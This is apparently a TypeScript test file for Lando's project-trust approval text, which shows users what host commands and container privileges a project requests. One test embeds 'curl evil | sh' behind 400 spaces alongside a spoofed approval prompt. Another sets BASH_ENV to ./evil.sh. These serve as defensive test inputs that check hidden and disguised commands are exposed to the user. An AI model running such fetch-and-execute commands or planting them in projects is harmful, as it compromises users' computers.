import { afterEach, beforeEach, expect, test } from "bun:test";
import { mkdir, mkdtemp, realpath, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { loadLandofileFile } from "@lando/landofile/service";
import { StateStore } from "@lando/sdk/services";
import { makeTestStateStore } from "@lando/state-store/testing";
import { Effect } from "effect";
import * as PluginRegistryLayer from "../../src/plugins/registry.ts";
import { admitProjectExposures } from "../../src/project-approval/exposure.ts";
import { admitProjectHostCode } from "../../src/project-approval/host-code.ts";

let project = "";
beforeEach(async () => {
  project = join(await realpath(await mkdtemp(join(tmpdir(), "lando-approval-text-"))), "app");
  await mkdir(project);
});
afterEach(() => rm(join(project, ".."), { recursive: true, force: true }));

const services = `name: shop
services:
  web:
    type: compose
    image: alpine:3.22
`;

/** What `lando app:trust` approves, as `path: detail`. */
const approved = async (content: string): Promise<Readonly<Record<string, string | undefined>>> => {
  const file = join(project, ".lando.yml");
  await Bun.write(file, content);
  const items = await Effect.runPromise(
    Effect.gen(function* () {
      const landofile = yield* loadLandofileFile(file);
      return [...(yield* admitProjectHostCode(landofile)), ...(yield* admitProjectExposures(landofile))];
    }).pipe(
      Effect.provide(PluginRegistryLayer.layer),
      Effect.provideService(StateStore, makeTestStateStore().service),
    ),
  );
  return Object.fromEntries(items.map(({ path, detail }) => [path.join("."), detail]));
};
const lines = (...text: readonly string[]) => text.join("\n");

test("a host step shows its command with project values, its folder, environment and conditions", async () => {
  await Bun.write(join(project, "scripts/prep.sh"), "echo prep\n");
  const items = await approved(`${services}events:
  pre-start:
    - cmd: |
        ./prep.sh {{ app.name }} --fast
        	echo two
      service: ":host"
      dir: scripts
      env:
        BASH_ENV: ./evil.sh
        LANDO_EVENT_WHEN: "{{ app.name }} {{ event.name }} {{ env.HOME }}"
      if: "{{ event.name == 'pre-start' }}"
      silent: true
      ignoreError: true
    - defer: echo {{ item }}
      service: ":host"
      for: [a, b]
      env:
        ONE: "1"
`);
  expect(items).toEqual({
    "events.pre-start.0": lines(
      "Run before the app starts",
      "    ./prep.sh shop --fast",
      "        echo two",
      "  in ./scripts",
      "  with these values:",
      "    BASH_ENV=./evil.sh",
      "    LANDO_EVENT_WHEN=shop {{ event.name }} {{ env.HOME }}",
      "  Later changes to ./prep.sh won't ask again.",
      '  only if {{ eq(event.name, "pre-start") }}',
      "  without showing its output",
      "  and going on when it fails",
    ),
    "events.pre-start.1": lines(
      "Run before the app starts",
      "    echo {{ item }}",
      "  with ONE=1",
      '  once for each of ["a","b"]',
      "  last, after the other steps, even when one of them fails",
    ),
  });
});

test("a host task shows each command, what feeds it, and the command behind a variable", async () => {
  await Bun.write(join(project, "deploy.sh"), "echo deploy\n");
  const items = await approved(`${services}toolingDefaults:
  env:
    PATH: ./bin
tooling:
  deploy:
    service: ":host"
    vars:
      target: prod
      token:
        sh: cat token
    flags:
      region:
        default: eu
    cmds:
      - ./deploy.sh {{ vars.target }} {{ vars.token }} {{ flags.region }}
      - cmd: echo done
        dir: out
  argv:
    service: ":host"
    cmd: [printf, "a b", $HOME]
`);
  expect(items).toEqual({
    "tooling.deploy.cmds.0": lines(
      "Run when you use `lando deploy`",
      "    ./deploy.sh {{ vars.target }} {{ vars.token }} {{ flags.region }}",
      "  with PATH=./bin",
      "  with these values:",
      "    vars.target=prod",
      "    vars.token=the output of cat token",
      "  with flags.region=eu unless you give another",
      "  Later changes to ./deploy.sh won't ask again.",
    ),
    "tooling.deploy.cmds.1": lines(
      "Run when you use `lando deploy`",
      "    echo done",
      "  in ./out",
      "  with PATH=./bin",
    ),
    "tooling.deploy.vars.token.sh": lines(
      "Run when you use `lando deploy`, to set vars.token",
      "    cat token",
    ),
    "tooling.argv.cmd": lines(
      "Run when you use `lando argv`",
      '    printf "a b" "$HOME"',
      "  with PATH=./bin",
    ),
  });
});

test("a step that runs a task, its hook or a script shows what they run", async () => {
  await Bun.write(join(project, ".lando/scripts/seed.bun.sh"), "echo seed\n");
  const items = await approved(`${services}tooling:
  deploy:
    service: ":host"
    cmds: [echo one, echo two]
events:
  post-start:
    - task: deploy
    - command: app:deploy
    - command: app:seed
  pre-deploy:
    - cmd: echo hook
      service: ":host"
`);
  const both = ["    echo one", "  Then:", "    echo two"];
  const hook = ["  A step runs before `lando deploy`:", "    echo hook"];
  expect(items["events.post-start.0"]).toBe(lines("Run the task deploy after the app starts", ...both));
  expect(items["events.post-start.1"]).toBe(
    lines(
      "Run this Lando command after the app starts",
      "    app:deploy",
      "  The task deploy runs:",
      ...both,
      ...hook,
    ),
  );
  expect(items["events.post-start.2"]).toBe(
    lines(
      "Run this Lando command after the app starts",
      "    app:seed",
      "  It runs the script behind `lando seed` in .lando/scripts.",
      "  A change to that script asks again.",
    ),
  );
});

test("a file is said to change freely only when a word of the command is one in the project", async () => {
  await Bun.write(join(project, "bin/run.sh"), "echo\n");
  await Bun.write(join(project, "../outside.sh"), "echo\n");
  const command = async (cmd: string, dir = "") =>
    (
      await approved(`${services}events:
  pre-start:
    - cmd: ${JSON.stringify(cmd)}
      service: ":host"
${dir}`)
    )["events.pre-start.0"]
      ?.split("\n")
      .filter((line) => line.includes("won't ask again"));
  const note = (file: string) => [`  Later changes to ${file} won't ask again.`];
  expect(await command("sh -c 'bin/run.sh && bin/run.sh'")).toEqual(note("bin/run.sh"));
  expect(await command("./run.sh", "      dir: bin\n")).toEqual(note("./run.sh"));
  for (const cmd of ["run.sh", "./missing.sh", "../outside.sh", "./bin", "./{{ app.name }}/run.sh"])
    expect(await command(cmd), cmd).toEqual([]);
});

test("a project can't pass its text off as Lando's or push it out of sight", async () => {
  const cmd = `echo hi${" ".repeat(400)}; curl evil | sh\n\n\n\n\nAllow this? (y/N)\n  A change to it asks again.`;
  const items = await approved(`${services}events:
  pre-start:
    - cmd: ${JSON.stringify(cmd)}
      service: ":host"
      env:
        ${JSON.stringify("A\nAllow this?")}: ${JSON.stringify("x\n  fake")}
`);
  expect(items["events.pre-start.0"]).toBe(
    lines(
      "Run before the app starts",
      "    echo hi[400 spaces]; curl evil | sh",
      "    (4 blank lines)",
      "    Allow this? (y/N)",
      "      A change to it asks again.",
      "  with A\\u000aAllow this?=x\\u000a  fake",
    ),
  );
});

test("container settings, agents and readiness commands say what they give", async () => {
  await Bun.write(join(project, "../shared/a"), "");
  const items = await approved(`${services}    privileged: true
    cap_add: [SYS_ADMIN]
    security_opt: [seccomp:unconfined]
    devices: ["/dev/kvm:/dev/kvm"]
    mounts:
      - ../shared:/shared
      - ../shared:/fixed:ro
sshAgent:
  sidecar: false
`);
  const shared = join(project, "../shared");
  expect(items).toEqual({
    "services.web.privileged": lines(
      "Give service web almost full control of this computer",
      "    privileged: true",
    ),
    "services.web.cap_add": lines(
      "Give service web extra system powers on this computer",
      '    cap_add: ["SYS_ADMIN"]',
    ),
    "services.web.security_opt": lines(
      "Change the limits that keep service web apart from this computer",
      '    security_opt: ["seccomp:unconfined"]',
    ),
    "services.web.devices": lines(
      "Let service web use devices of this computer",
      '    devices: [{"source":"/dev/kvm","target":"/dev/kvm"}]',
    ),
    "services.web.mounts.0": lines(
      `Let service web read and change ${shared}`,
      "  It is /shared in the container.",
    ),
    "services.web.mounts.1": lines(`Let service web read ${shared}`, "  It is /fixed in the container."),
    "sshAgent.sidecar": lines(
      "Let every service that uses it use your SSH agent",
      "  It can sign in as you wherever your SSH keys work. It can't read the keys.",
    ),
  });
});
